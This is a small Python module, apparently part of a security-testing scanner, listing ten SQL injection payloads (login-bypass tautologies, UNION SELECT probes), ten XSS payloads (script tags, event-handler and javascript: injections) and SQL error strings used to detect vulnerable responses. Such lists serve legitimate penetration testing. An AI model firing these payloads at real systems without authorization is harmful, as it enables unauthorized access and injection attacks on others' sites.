"""
Payload Database untuk Testing Keamanan
OPTIMIZED: Top 10 most effective payloads only
"""
from typing import Final

# SQL Injection Payloads - Top 10 Most Effective
SQL_PAYLOADS: Final[tuple] = (
    "' OR '1'='1",
    "' OR 1=1--",
    "admin' --",
    "' OR 'x'='x",
    "1' OR '1'='1' /*",
    "') OR ('1'='1",
    "' UNION SELECT NULL--",
    "1' AND '1'='1",
    "' OR 1=1#",
    "admin'/*"
)

# XSS Payloads - Top 10 Most Effective
XSS_PAYLOADS: Final[tuple] = (
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<iframe src=javascript:alert('XSS')>",
    "<body onload=alert('XSS')>",
    "<input onfocus=alert('XSS') autofocus>",
    "<marquee onstart=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    "'\"><script>alert('XSS')</script>"
)

# SQL Error Patterns untuk Deteksi
SQL_ERROR_PATTERNS: Final[tuple] = (
    "sql syntax",
    "mysql_fetch",
    "syntax error",
    "unclosed quotation",
    "database error",
    "warning: mysql",
    "ora-01756",
    "postgresql"
)
